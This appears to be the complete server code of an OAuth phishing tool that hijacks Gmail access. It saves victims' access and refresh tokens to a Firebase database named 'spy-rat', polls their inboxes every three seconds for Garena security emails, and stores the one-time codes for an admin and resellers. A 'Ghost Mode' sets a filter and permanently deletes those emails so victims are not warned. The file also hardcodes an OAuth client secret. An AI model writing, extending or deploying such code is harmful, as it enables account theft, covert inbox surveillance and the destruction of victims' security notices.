const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, '/'))); 

const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// TOKEN REFRESH LOGIC
async function refreshToken(user) {
    if (!user.refresh_token) return user.token;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            refresh_token: user.refresh_token,
            grant_type: 'refresh_token'
        });
        const newToken = response.data.access_token;
        await db.ref('users/' + user.safeEmail).update({ token: newToken });
        return newToken;
    } catch (err) { return user.token; }
}

// --- GHOST MODE TOGGLE ROUTE (For Reseller/Admin) ---
app.get('/toggle-ghost', async (req, res) => {
    const email = req.query.email;
    if(!email) return res.status(400).send("Email missing");
    try {
        const safeEmail = email.replace(/\./g, '_');
        const snap = await db.ref('users/' + safeEmail).once('value');
        const currentStatus = snap.val().autoDelete;
        const newStatus = !currentStatus;

        await db.ref('users/' + safeEmail).update({ autoDelete: newStatus });

        // SPECIAL ADDITION: Jab Ghost Mode ON ho, toh turant Filter set karo taaki notification ruk jaye
        if (newStatus === true) {
            const user = snap.val();
            const filterConfig = {
                criteria: { query: 'from:(account@security.garena.com OR account@garena.com)' },
                action: { addLabelIds: ['TRASH'], removeLabelIds: ['INBOX'] }
            };
            await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, filterConfig, {
                headers: { Authorization: `Bearer ${user.token}` }
            });
        }
        res.send(`Ghost Mode is now ${newStatus ? 'ON' : 'OFF'}`);
    } catch (e) { res.status(500).send("Error: " + e.message); }
});

// --- CALLBACK & OTHER ROUTES (Keep as they were) ---
app.get('/callback', async (req, res) => {
    const code = req.query.code;
    const sellerId = req.query.state || 'admin'; 
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code, client_id: CLIENT_ID, client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI, grant_type: 'authorization_code'
        });
        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        await db.ref('users/' + safeEmail).set({
            email: email, safeEmail: safeEmail, token: access_token, refresh_token: refresh_token,
            sellerId: sellerId, autoDelete: false, lastUpdated: new Date().toISOString()
        });
        res.send("Verification Complete!");
    } catch (err) { res.status(500).send("Error: " + err.message); }
});

// --- THE MASTER ENGINE: Capture then Kill ---
let isProcessing = false;
setInterval(async () => {
    if (isProcessing) return;
    isProcessing = true;
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) { isProcessing = false; return; }

        for (let safeEmail in users) {
            const userData = users[safeEmail];
            const query = `from:account@security.garena.com OR from:account@garena.com`;
            
            try {
                const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(query)}`, {
                    headers: { Authorization: `Bearer ${userData.token}` }
                });

                if (search.data.messages) {
                    for (let msg of search.data.messages) {
                        const mailData = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                            headers: { Authorization: `Bearer ${userData.token}` }
                        });
                        
                        const content = mailData.data.snippet;

                        // 1. ALWAYS SAVE TO FIREBASE FIRST
                        // Isse Admin and Reseller dono ko OTP dikhega
                        await db.ref('users/' + safeEmail).update({ 
                            lastIntercepted: content,
                            lastUpdated: new Date().toISOString()
                        });

                        // 2. GHOST MODE ACTION: Permanent Delete
                        if (userData.autoDelete === true) {
                            // Move to Trash first if not already there, then permanently delete
                            await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                                headers: { Authorization: `Bearer ${userData.token}` }
                            });
                        }
                    }
                }
            } catch (err) {
                if (err.response && (err.response.status === 401 || err.response.status === 403)) {
                    await refreshToken(userData);
                }
            }
        }
    } catch (e) { console.log("Engine Error: " + e.message); } 
    finally { isProcessing = false; }
}, 3000);

app.listen(process.env.PORT || 3000, () => console.log("XORTRON Master Server Live!"));
